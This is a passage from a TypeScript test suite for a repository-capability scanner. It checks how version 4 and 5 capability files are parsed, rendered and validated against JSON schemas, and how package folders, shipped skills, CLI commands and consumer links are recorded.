      ROW().replace('"statedBy":', '"specifications":["SPEC.md"],"statedBy":'),
      ROW().replace('"statedBy":', '"episodes":["miadi-chronicle:120"],"statedBy":'),
    ];
    for (const [i, row] of variants.entries()) {
      const older = [HEADER(repository, { version: i + 1 }), row, ''].join('\n');
      expect(renderCapabilityFile(repository, parseCapabilityFile(older).rows)).toBe(older);
    }
    expect(parseCapabilityFile(renderCapabilityFile(repository, [{ ...base, systems: [system] }])).header?.version).toBe(4);
    expect(parseCapabilityFile(renderCapabilityFile(repository, [subject])).header?.version).toBe(4);
  });

  it('keeps authored links and systems while replacing stale scan findings', () => {
    const result = stateCapabilityRow([{ ...subject, components: [command] }], {
      kind: 'plugin', name: 'score', by: 'Ava', at: later.now.toISOString(), repository,
      components: [skill, skill], systems: [system, system],
    });
    expect(result).toMatchObject({ rows: [{ components: [command, skill], declaredComponents: [skill], systems: [system] }] });
    if (!('rows' in result)) throw new Error(result.error);
    const rescanned = mergeCapabilityFile(result.rows, [subject]);
    expect(rescanned.rows).toMatchObject([{ components: [skill], declaredComponents: [skill], systems: [system] }]);
    const rendered = renderCapabilityFile(repository, rescanned.rows);
    const parsed = parseCapabilityFile(rendered, { mode: 'write' });
    expect(parsed.issues).toEqual([]);
    expect(renderCapabilityFile(repository, parsed.rows)).toBe(rendered);
    expect(capabilityFileFacets(parsed.rows, { repository, commit: 'deadbeef' })[0]).toMatchObject({ systems: [system], components: [skill] });
    expect(capabilityFileFacets(parsed.rows, { repository, commit: 'deadbeef' })[0]).not.toHaveProperty('declaredComponents');
    expect(mergeCapabilityFile(parsed.rows, [subject]).changed).toEqual([]);

    const component = { ...JSON.parse(ROW()), plugin } as CapabilityFileRow;
    expect(mergeCapabilityFile([component], [JSON.parse(ROW())]).rows[0]).not.toHaveProperty('plugin');
  });

  it('grounds a plugin in its verified manifest and rejects links with the wrong purpose', () => {
    const input = { kind: 'plugin', name: 'score', by: 'Ava', at: later.now.toISOString(), path: 'claude/score', repository } as const;
    expect(stateCapabilityRow([], { ...input, pluginManifest: manifest })).toMatchObject({ rows: [{ kind: 'plugin', address: plugin, grounding: [manifest] }] });
    const moved = 'claude/new-score/.claude-plugin/plugin.json';
    const old = { ...subject, grounding: [manifest, 'evidence.md', moved], systems: [system] };
    expect(stateCapabilityRow([old], { ...input, path: 'claude/new-score', pluginManifest: moved, components: [skill] }))
      .toMatchObject({ rows: [{ grounding: [moved, 'evidence.md'], systems: [system] }] });
    expect(stateCapabilityRow([], { ...input, pluginManifest: 'claude/else/.claude-plugin/plugin.json' })).toHaveProperty('error');
    expect(stateCapabilityRow([subject], { ...input, pluginManifest: manifest, systems: ['rise://acme/tool/rispecs/../score.sysdf.json'] })).toHaveProperty('error');
    expect(stateCapabilityRow([subject], { ...input, pluginManifest: manifest, components: ['miadi-capability://acme/else/skill/greet'] })).toHaveProperty('error');
    const oldHeader = HEADER(repository, { version: 3 });
    expect(parseCapabilityFile(oldHeader + '\n' + JSON.stringify(subject), { mode: 'write' }).issues).toMatchObject([{ severity: 'error', line: 2 }]);
  });

  it('matches the published v4 schema for individual lines', () => {
    const require = createRequire(__filename);
    const Ajv = createRequire(require.resolve('ajv-formats'))('ajv/dist/2020').default;
    const addFormats = require('ajv-formats').default ?? require('ajv-formats');
    const ajv = new Ajv({ allErrors: true });
    addFormats(ajv);
    const schema = JSON.parse(fs.readFileSync(path.join(__dirname, '../src/developer-repository-mapping/schema/repository-capabilities.v4.schema.json'), 'utf8'));
    const validate = ajv.compile(schema);
    const header = HEADER(repository, { version: 4 });
    expect(validate(JSON.parse(header))).toBe(true);
    const cases = [
      { ...subject, systems: [system], components: [command], declaredComponents: [command] },
      { ...subject, systems: [system, system] },
      { ...subject, systems: [system.replace('.sysdf.json', '.smdf.json')] },
      { ...subject, systems: [system + '\n'] },
      { ...subject, systems: ['rise://acme/tool/.git/system.sysdf.json'] },
      { ...subject, systems: ['rise://acme/tool/rispecs/example~same.sysdf.json@topic/review'] },
      { ...subject, systems: [`rise://acme/tool/${'a/'.repeat(17)}score.sysdf.json`] },
      { ...subject, components: [command.replace('/command/', '/plugin/')] },
      { ...subject, components: [command + '/../else'] },
      { ...subject, plugin },
      { ...JSON.parse(ROW()), components: [command] },
      { ...JSON.parse(ROW()), plugin },
      { ...JSON.parse(ROW()), plugin: 'miadi-capability://acme/tool/plugin/@scope/score' },
    ];
    for (const row of cases) {
      const read = parseCapabilityFile(header + '\n' + JSON.stringify(row), { mode: 'write' });
      expect({ row, valid: validate(row) }).toEqual({ row, valid: read.issues.every((issue) => issue.severity !== 'error') });
    }
  });
});

describe('format version 5: package folders, shipped skills, a CLI\'s commands, capabilities being built, and who reads them', () => {
  /** A repository shaped like one with a root package and package folders no workspace joins. */
  function folders(): string {
    const dir = repo();
    put(dir, 'miaco/package.json', JSON.stringify({ name: 'mia-co', version: '1.0.0', description: 'Decomposes a prompt.', bin: { miaco: 'dist/cli.js' }, files: ['dist', 'skills'] }));
    put(dir, 'miaco/skills/miaco/SKILL.md', '---\nname: miaco\ndescription: Decompose a prompt with miaco\n---\n');
    put(dir, 'miaco/src/commands/steer.ts', 'export const steer = 1;\n');
    put(dir, 'miaco/docs/draft/SKILL.md', '---\nname: draft\ndescription: A draft the package does not ship\n---\n');
    put(dir, 'miatel/package.json', JSON.stringify({ name: 'miatel', version: '0.1.0', description: 'Subscribes to events.' }));
    put(dir, 'tests/fixtures/sample/package.json', JSON.stringify({ name: 'a-fixture' }));
    put(dir, 'internal/package.json', JSON.stringify({ name: 'internal-tool', private: true }));
    commit(dir);
    return dir;
  }
  const keys = (rows: readonly { kind: string; name: string }[]) => rows.map((r) => `${r.kind}/${r.name}`).sort();

  it('#185: a package.json nobody declared is said with the command that reads it, and the header\'s folders are read with the root', async () => {
    const dir = folders();
    const bare = await scanRepository(dir, { ...opts, includeWorkingPluginEnrollments: true });
    expect(keys(bare.fileRows)).toEqual(['cli/tool', 'package/@acme/tool', 'skill/draft', 'skill/greet', 'skill/miaco']);
    // It is said to whoever prepares the file, not to every reader of the repository.
    expect((await scanRepository(dir, opts)).issues).toEqual([]);
    // The fixture and the private package are not candidates; the two published ones are named with their folders.
    expect(bare.issues).toEqual([{ severity: 'warning', file: CAPABILITY_FILE, message: expect.stringMatching(/^2 package\.json files name packages this scan did not read \(mia-co in miaco, miatel in miatel\).*--package-folders miaco,miatel$/) }]);

    const declared = await scanRepository(dir, { ...opts, packageFolders: ['miaco', 'miatel'] });
    expect(declared.issues).toEqual([]);
    expect(keys(declared.fileRows)).toEqual(['cli/miaco', 'cli/tool', 'package/@acme/tool', 'package/mia-co', 'package/miatel', 'skill/draft', 'skill/greet', 'skill/miaco']);
    const written = await writeCapabilityFile(dir, declared, { write: true });
    expect(JSON.parse(written.text.split('\n')[0]!)).toEqual({ schema: 'medicine-wheel/repository-capabilities', version: 5, repository: 'acme/tool', packages: ['miaco', 'miatel'] });

    // The next scan reads the folders from the working file, then from the committed one. Nothing changes, dates included.
    const again = await writeCapabilityFile(dir, await scanRepository(dir, { ...later, includeWorkingPluginEnrollments: true }), { write: true });
    expect([again.differs, again.added, again.removed]).toEqual([false, [], []]);
    commit(dir);
    expect(keys((await readRepositoryCapabilities(dir, later)).fileRows)).toContain('package/miatel');
    // A statement rewrites the file and keeps the header's folders.
    await stateCapability(dir, { kind: 'package', name: 'miatel', by: 'Ava', statement: 'Subscribes to what miaco publishes.', now: later.now });
    expect(parseCapabilityFile(fs.readFileSync(path.join(dir, CAPABILITY_FILE), 'utf8')).header?.packages).toEqual(['miaco', 'miatel']);
    // A folder that holds no package.json is said, and a path outside the repository is refused.
    expect((await scanRepository(dir, { ...opts, packageFolders: ['miaco', 'nowhere'] })).issues.map((i) => i.message).join('\n')).toMatch(/declared package folder nowhere holds no package\.json/);
    await expect(scanRepository(dir, { ...opts, packageFolders: ['../else'] })).rejects.toThrow(/not a package folder/);
    // Declaring none removes the header's list, and the file goes back to the version its rows need.
    const cleared = await writeCapabilityFile(dir, await scanRepository(dir, { ...later, packageFolders: [] }), { write: false });
    expect(JSON.parse(cleared.text.split('\n')[0]!)).not.toHaveProperty('packages');
  });

  it('#185: the root package is read beside a pnpm workspace that does not list it', () => {
    expect(workspaceGlobs(undefined, 'packages:\n  - miaco\n')).toEqual(['.', 'miaco']);
    expect(workspaceGlobs(JSON.stringify({ workspaces: ['src/*'] }), undefined, ['./tools/', 'src/*'])).toEqual(['.', 'src/*', 'tools']);
    expect(workspaceGlobs()).toEqual(['.']);
    expect(packageManifests(['.', 'src/*', 'tools'], ['package.json', 'src/a/package.json', 'src/a/b/package.json', 'tools/package.json'])).toEqual(['package.json', 'src/a/package.json', 'tools/package.json']);
    expect(unreadPackageManifests(['package.json', 'a/package.json', 'node_modules/x/package.json', 'deep/er/package.json', 'tests/mcp/package.json', 'x/fixtures/f/package.json', 'examples/e/package.json', 'templates/t/package.json'], ['package.json'])).toEqual(['a/package.json', 'deep/er/package.json']);
  });

  it('#187: a SKILL.md a package\'s files ship names that package, and is read at its stage until someone states its own', async () => {
    expect(shipsFile(['dist', 'skills'], 'skills/miaco/SKILL.md')).toBe(true);
    expect(shipsFile(['./skills/'], 'skills/miaco/SKILL.md')).toBe(true);
    expect(shipsFile(['skills/**'], 'skills/miaco/SKILL.md')).toBe(true);
    expect(shipsFile(['skills/*/SKILL.md'], 'skills/miaco/SKILL.md')).toBe(true);
    expect(shipsFile(['skills', '!skills/miaco'], 'skills/miaco/SKILL.md')).toBe(false);
    expect(shipsFile(['dist'], 'skills/miaco/SKILL.md')).toBe(false);
    expect(shipsFile(['skill'], 'skills/miaco/SKILL.md')).toBe(false);
    // No files list: what ships depends on ignore files the scan does not read, so it says nothing.
    expect(shipsFile(undefined, 'skills/miaco/SKILL.md')).toBe(false);

    const dir = folders();
    await writeCapabilityFile(dir, await scanRepository(dir, { ...opts, packageFolders: ['miaco', 'miatel'] }), { write: true });
    expect(rowOf(dir, 'miaco')).toMatchObject({ kind: 'cli', package: 'mia-co' });
    const skill = parseCapabilityFile(fs.readFileSync(path.join(dir, CAPABILITY_FILE), 'utf8')).rows.find((r) => r.kind === 'skill' && r.name === 'miaco')!;
    expect(skill).toMatchObject({ package: 'mia-co', grounding: ['miaco/skills/miaco/SKILL.md'] });
    // A skill in the package's folder that its files do not ship, and one in the root package with no files list, name no package.
    expect(rowOf(dir, 'draft')).not.toHaveProperty('package');
    expect(rowOf(dir, 'greet')).not.toHaveProperty('package');

    await stateCapability(dir, { kind: 'package', name: 'mia-co', by: 'claude-fable-5-2', stage: 'released', stageGrounding: ['npm:mia-co@1.0.0'], now: later.now });
    commit(dir);
    const read = await readRepositoryCapabilities(dir, later);
    const stageOf = (id: string) => read.capabilities.find((c) => c.nodeId === id)?.stage;
    const inherited = { stage: 'released', statedBy: 'claude-fable-5-2', grounding: ['npm:mia-co@1.0.0', 'miadi-capability://acme/tool/package/mia-co'] };
    expect(stageOf('capability:skill-miaco')).toMatchObject(inherited);
    expect(stageOf('capability:cli-miaco')).toMatchObject(inherited);
    expect(stageOf('capability:skill-draft')).toBeUndefined();
    // The file holds no stage for the skill: the reading is the package's, never copied into the row.
    expect(skill).not.toHaveProperty('stage');
    await stateCapability(dir, { kind: 'skill', name: 'miaco', by: 'Ava', stage: 'implementation', stageGrounding: ['acme/tool#7'], now: later.now });
    commit(dir);
    expect((await readRepositoryCapabilities(dir, later)).capabilities.find((c) => c.nodeId === 'capability:skill-miaco')?.stage).toMatchObject({ stage: 'implementation', statedBy: 'Ava' });

    // Out of the package's files, the row stops naming the package.
    put(dir, 'miaco/package.json', JSON.stringify({ name: 'mia-co', version: '1.0.1', description: 'Decomposes a prompt.', bin: { miaco: 'dist/cli.js' }, files: ['dist'] }));
    commit(dir);
    await writeCapabilityFile(dir, await scanRepository(dir, { ...later, includeWorkingPluginEnrollments: true }), { write: true });
    expect(parseCapabilityFile(fs.readFileSync(path.join(dir, CAPABILITY_FILE), 'utf8')).rows.find((r) => r.kind === 'skill' && r.name === 'miaco')).not.toHaveProperty('package');
  });

  it('#188: a command of a CLI is enrolled by naming its file, carried by its CLI, and confirmed at each commit', async () => {
    const dir = folders();
    await writeCapabilityFile(dir, await scanRepository(dir, { ...opts, packageFolders: ['miaco', 'miatel'] }), { write: true });
    const steer = { kind: 'command' as const, name: 'miaco/steer', by: 'claude-fable-5-2', now: later.now };
    await expect(stateCapability(dir, { ...steer, name: 'nope/steer', statement: 'Steers.', path: 'miaco/src/commands/steer.ts' })).rejects.toThrow(/holds no cli\/nope/);
    await expect(stateCapability(dir, { ...steer, name: 'steer', statement: 'Steers.', path: 'miaco/src/commands/steer.ts' })).rejects.toThrow(/names no CLI/);
    await expect(stateCapability(dir, { ...steer, statement: 'Steers.', path: 'miaco/src/commands/gone.ts' })).rejects.toThrow(/not a file in this repository/);
    await expect(stateCapability(dir, { ...steer, statement: 'Steers.', path: '../outside.ts' })).rejects.toThrow(/not a file in this repository/);
    await expect(stateCapability(dir, { ...steer, statement: 'Steers.' })).rejects.toThrow(/name the file that defines it with --path/);

    const { row } = await stateCapability(dir, { ...steer, statement: 'Steers a decomposition. --within limits it to one part.', path: './miaco/src/commands/steer.ts' });
    expect(row).toMatchObject({ kind: 'command', address: 'miadi-capability://acme/tool/command/miaco/steer', cli: 'miadi-capability://acme/tool/cli/miaco', grounding: ['miaco/src/commands/steer.ts'], status: 'clear', revision: 'pending' });

    const scan = await scanRepository(dir, { ...later, includeWorkingPluginEnrollments: true });
    expect(scan.issues).toEqual([]);
    expect(scan.fileRows.find((r) => r.kind === 'cli' && r.name === 'miaco')?.commands).toEqual(['miadi-capability://acme/tool/command/miaco/steer']);
    const written = await writeCapabilityFile(dir, scan, { write: true });
    expect(written.text).toContain('"version":5');
    expect(rowOf(dir, 'miaco/steer')).toMatchObject({ statement: 'Steers a decomposition. --within limits it to one part.', statedBy: 'claude-fable-5-2', cli: 'miadi-capability://acme/tool/cli/miaco' });
    commit(dir);
    const read = await readRepositoryCapabilities(dir, later);
    expect(read.issues).toEqual([]);
    expect(read.capabilities.find((c) => c.nodeId === 'capability:command-miaco-steer')).toMatchObject({ cli: 'miadi-capability://acme/tool/cli/miaco', grounding: [expect.stringMatching(/^acme\/tool@[0-9a-f]{12}:miaco\/src\/commands\/steer\.ts$/)] });
    expect(read.capabilities.find((c) => c.nodeId === 'capability:cli-miaco')?.commands).toEqual(['miadi-capability://acme/tool/command/miaco/steer']);
    // A command stands where its CLI stands, which is where its package stands, until someone states the command's own stage.
    expect(read.capabilities.find((c) => c.nodeId === 'capability:command-miaco-steer')).not.toHaveProperty('stage');
    await stateCapability(dir, { kind: 'package', name: 'mia-co', by: 'Ava', stage: 'released', stageGrounding: ['npm:mia-co@1.0.0'], now: later.now });
    commit(dir);
    expect((await readRepositoryCapabilities(dir, later)).capabilities.find((c) => c.nodeId === 'capability:command-miaco-steer')?.stage).toMatchObject({ stage: 'released', statedBy: 'Ava', grounding: ['npm:mia-co@1.0.0', 'miadi-capability://acme/tool/package/mia-co'] });
    // A rescan of the same files changes nothing.
    expect((await writeCapabilityFile(dir, await scanRepository(dir, { ...later, includeWorkingPluginEnrollments: true }), { write: false })).differs).toBe(false);

    // The file that defined it is gone: the row is the file's claim, reported and not read, and the CLI stops listing it.
    fs.rmSync(path.join(dir, 'miaco/src/commands/steer.ts'));
    commit(dir);
    const after = await readRepositoryCapabilities(dir, later);
    expect(after.capabilities.map((c) => c.nodeId)).not.toContain('capability:command-miaco-steer');
    expect(after.issues.map((i) => i.message).join('\n')).toMatch(/command\/miaco\/steer: the file that defines it .* is not in this commit/);
    expect(after.capabilities.find((c) => c.nodeId === 'capability:cli-miaco')).not.toHaveProperty('commands');
  });

  it('#188: a capability being built is added and read at prototype or implementation, grounded in where the work is', async () => {
    const dir = folders();
    await writeCapabilityFile(dir, await scanRepository(dir, { ...opts, packageFolders: ['miaco', 'miatel'] }), { write: true });
    const route = { kind: 'command' as const, name: 'miaco/route', by: 'claude-fable-5-2', statement: 'Asks which team carries each action step.', now: later.now };
    // A commit or a file does not say where work in progress is: an issue, a pull request or a branch does.
    await expect(stateCapability(dir, { ...route, stage: 'implementation', stageGrounding: ['miaco/src/route.ts'] })).rejects.toThrow(/being built there/);
    await expect(stateCapability(dir, { ...route, stage: 'released', stageGrounding: ['acme/tool#97'] })).rejects.toThrow(/holds no command\/miaco\/route/);
    const { row } = await stateCapability(dir, { ...route, stage: 'implementation', stageGrounding: ['acme/tool#97'], issues: ['acme/tool#97'] });
    expect(row).toMatchObject({ cli: 'miadi-capability://acme/tool/cli/miaco', stage: { stage: 'implementation', grounding: ['acme/tool#97'] }, grounding: ['acme/tool#97'], status: 'clear' });
    await stateCapability(dir, { kind: 'skill', name: 'next', by: 'Ava', statement: 'Plans the next release.', stage: 'prototype', stageGrounding: ['acme/tool@feat/next-skill'], now: later.now });
    commit(dir);
    const read = await readRepositoryCapabilities(dir, later);
    expect(read.issues).toEqual([]);
    expect(read.capabilities.find((c) => c.nodeId === 'capability:command-miaco-route')?.stage?.stage).toBe('implementation');
    expect(read.capabilities.find((c) => c.nodeId === 'capability:skill-next')?.stage).toMatchObject({ stage: 'prototype', grounding: ['acme/tool@feat/next-skill'] });
    // The commit carries no such command, so the CLI does not list it; a rescan keeps the row.
    expect(read.capabilities.find((c) => c.nodeId === 'capability:cli-miaco')).not.toHaveProperty('commands');
    const rescan = await writeCapabilityFile(dir, await scanRepository(dir, { ...later, includeWorkingPluginEnrollments: true }), { write: true });
    expect(rescan.keptByPerson).toEqual(['skill/next', 'command/miaco/route']);
    expect(builtElsewhere({ stage: { stage: 'implementation', statedBy: 'Ava', statedAt: later.now.toISOString(), grounding: ['a file'] } })).toBe(false);
    expect(builtElsewhere({ stage: { stage: 'released', statedBy: 'Ava', statedAt: later.now.toISOString(), grounding: ['acme/tool#1'] } })).toBe(false);
  });

  it('#188: a capability names what reads it where no package.json says so, and the map answers it', async () => {
    const dir = folders();
    await writeCapabilityFile(dir, await scanRepository(dir, { ...opts, packageFolders: ['miaco', 'miatel'] }), { write: true });
    const said = { kind: 'cli' as const, name: 'miaco', by: 'claude-fable-5-2', now: later.now };
    const core = 'miadi-capability://acme/site/package/@acme/pde-core';
    const page = 'https://site.example.org/pde';
    await expect(stateCapability(dir, { ...said, consumers: ['@acme/pde-core'] })).rejects.toThrow(/not a consumer/);
    await expect(stateCapability(dir, { ...said, reads: 'Reads the folders.' })).rejects.toThrow(/said of a consumer/);
    await expect(stateCapability(dir, { ...said, consumers: [core], reads: Array(56).fill('word').join(' ') })).rejects.toThrow(/what it reads: 56 words/);
    await stateCapability(dir, { ...said, consumers: [core, page, core], reads: 'Reads the folders a decomposition writes.' });
    expect(rowOf(dir, 'miaco').consumers).toEqual([
      { consumer: core, reads: 'Reads the folders a decomposition writes.', statedBy: 'claude-fable-5-2', statedAt: later.now.toISOString() },
      { consumer: page, reads: 'Reads the folders a decomposition writes.', statedBy: 'claude-fable-5-2', statedAt: later.now.toISOString() },
    ]);
    // Saying it again of one consumer replaces what was said of that one and keeps the other.
    await stateCapability(dir, { ...said, by: 'Ava', consumers: [page], reads: 'Shows each decomposition as a page.' });
    expect(rowOf(dir, 'miaco').consumers?.map((c) => [c.consumer, c.statedBy])).toEqual([[core, 'claude-fable-5-2'], [page, 'Ava']]);
    // Never the scan's to say: a rescan keeps it, and it leaves the row's statement and revision as they were.
    const rescan = await writeCapabilityFile(dir, await scanRepository(dir, { ...later, includeWorkingPluginEnrollments: true }), { write: true });
    expect(rescan.differs).toBe(false);
    expect(rowOf(dir, 'miaco')).toMatchObject({ statedBy: SCAN_AUTHOR, revision: 'pending' });
    commit(dir);
    const map = await buildCapabilityMap([dir], later);
    expect(map.consumedBy).toEqual([
      { from: 'capability:cli-miaco', to: core, type: 'consumed-by', repository: 'repository:acme/tool', reads: 'Reads the folders a decomposition writes.', statedBy: 'claude-fable-5-2', statedAt: later.now.toISOString() },
      { from: 'capability:cli-miaco', to: page, type: 'consumed-by', repository: 'repository:acme/tool', reads: 'Shows each decomposition as a page.', statedBy: 'Ava', statedAt: later.now.toISOString() },
    ]);
  });

  it('writes version 5 only for what needs it, and a writer of version 4 keys in an older file is refused', () => {
    const base = JSON.parse(ROW()) as CapabilityFileRow;
    const cli = { ...base, kind: 'cli', name: 'tool', address: capabilityAddress('acme/tool', 'cli', 'tool'), package: '@acme/tool' } as CapabilityFileRow;
    const command = capabilityAddress('acme/tool', 'command', 'tool/run');
    const consumer = { consumer: 'https://example.org/reader', statedBy: 'Ava', statedAt: later.now.toISOString() };
    const version = (rows: CapabilityFileRow[], packages?: string[]) => parseCapabilityFile(renderCapabilityFile('acme/tool', rows, { packages })).header?.version;
    expect(version([base, cli])).toBe(1);
    expect(version([base], ['cli'])).toBe(5);
    expect(version([{ ...cli, commands: [command] }])).toBe(5);
    expect(version([{ ...base, consumers: [consumer] }])).toBe(5);
    expect(version([{ ...base, kind: 'command', name: 'tool/run', address: command, cli: cli.address }])).toBe(5);
    const older = HEADER('acme/tool', { version: 4 });
    expect(parseCapabilityFile(older + '\n' + JSON.stringify({ ...base, consumers: [consumer] }), { mode: 'write' }).issues).toMatchObject([{ severity: 'error', line: 2 }]);
    expect(parseCapabilityFile(HEADER('acme/tool', { version: 4, packages: ['cli'] }) + '\n', { mode: 'write' }).issues).toMatchObject([{ severity: 'error', line: 1 }]);
    // A reader of an older header still reads the row, and says what it found.
    expect(parseCapabilityFile(older + '\n' + JSON.stringify({ ...base, consumers: [consumer] })).rows).toHaveLength(1);
    // Every version 5 key is new, so a reader of version 4, which skips keys it does not know, still reads a CLI that lists its commands.
    expect(CAPABILITY_FILE_V5_KEYS.filter((key) => CAPABILITY_FILE_V4_KEYS.includes(key))).toEqual([]);
    expect(parseCapabilityFile(HEADER('acme/tool', { version: 5 }) + '\n' + JSON.stringify({ ...cli, components: [command] })).issues).toMatchObject([{ severity: 'error', line: 2 }]);
  });

  it('matches the published v5 schema for individual lines', () => {
    const require = createRequire(__filename);
    const Ajv = createRequire(require.resolve('ajv-formats'))('ajv/dist/2020').default;
    const addFormats = require('ajv-formats').default ?? require('ajv-formats');
    const ajv = new Ajv({ allErrors: true });
    addFormats(ajv);
    const validate = ajv.compile(JSON.parse(fs.readFileSync(path.join(__dirname, '../src/developer-repository-mapping/schema/repository-capabilities.v5.schema.json'), 'utf8')));
    const repository = 'acme/tool';
    const header = HEADER(repository, { version: 5 });
    const base = JSON.parse(ROW());
    const cliAddress = capabilityAddress(repository, 'cli', 'tool');
    const command = capabilityAddress(repository, 'command', 'tool/run');
    const cli = { ...base, kind: 'cli', name: 'tool', address: cliAddress, package: '@acme/tool' };
    const run = { ...base, kind: 'command', name: 'tool/run', address: command };
    const consumer = { consumer: 'miadi-capability://acme/site/package/@acme/pde-core', reads: 'Reads the folders.', statedBy: 'Ava', statedAt: later.now.toISOString() };
    for (const value of [
      { ...JSON.parse(header), packages: ['miaco', 'tools/*'] },
      { ...JSON.parse(header), packages: [] },
      { ...JSON.parse(header), packages: ['.'] },
      { ...JSON.parse(header), packages: ['./miaco'] },
      { ...JSON.parse(header), packages: ['miaco/'] },
      { ...JSON.parse(header), packages: ['../else'] },
      { ...JSON.parse(header), packages: ['/abs'] },
      { ...JSON.parse(header), packages: ['miaco', 'miaco'] },
      { ...JSON.parse(header), packages: ['two words'] },
    ]) {
      const read = parseCapabilityFile(JSON.stringify(value) + '\n', { mode: 'write' });
      expect({ value, valid: validate(value) }).toEqual({ value, valid: read.issues.every((issue) => issue.severity !== 'error') });
    }
    const cases = [
      { ...cli, commands: [command] },
      { ...cli, commands: [command, command] },
      { ...cli, commands: [] },
      { ...cli, commands: [capabilityAddress(repository, 'skill', 'greet')] },
      { ...cli, commands: [capabilityAddress(repository, 'command', 'run')] },
      { ...cli, components: [command] },
      { ...cli, declaredComponents: [command] },
      { ...base, commands: [command] },
      { ...run, cli: cliAddress },
      { ...run, cli: capabilityAddress(repository, 'plugin', 'tool') },
      { ...run, cli: cliAddress, plugin: capabilityAddress(repository, 'plugin', 'tool') },
      { ...base, cli: cliAddress },
      { ...base, consumers: [consumer] },
      { ...base, consumers: [{ ...consumer, consumer: 'https://site.example.org/pde' }] },
      { ...base, consumers: [{ consumer: consumer.consumer, statedBy: 'Ava', statedAt: consumer.statedAt }] },
      { ...base, consumers: [] },
      { ...base, consumers: [{ ...consumer, consumer: '@acme/pde-core' }] },
      { ...base, consumers: [{ ...consumer, consumer: 'http://site.example.org/pde' }] },
      { ...base, consumers: [{ ...consumer, statedBy: SCAN_AUTHOR }] },
      { ...base, consumers: [{ ...consumer, statedAt: '2026-11-08T00:00Z' }] },
      { ...base, consumers: [{ ...consumer, why: 'because' }] },
      { ...base, consumers: [{ ...consumer, consumer: 'miadi-capability://acme/site/package/../else' }] },
    ];
    for (const row of cases) {
      const read = parseCapabilityFile(header + '\n' + JSON.stringify(row), { mode: 'write' });
      expect({ row, valid: validate(row) }).toEqual({ row, valid: read.issues.every((issue) => issue.severity !== 'error') });
    }
  });
});
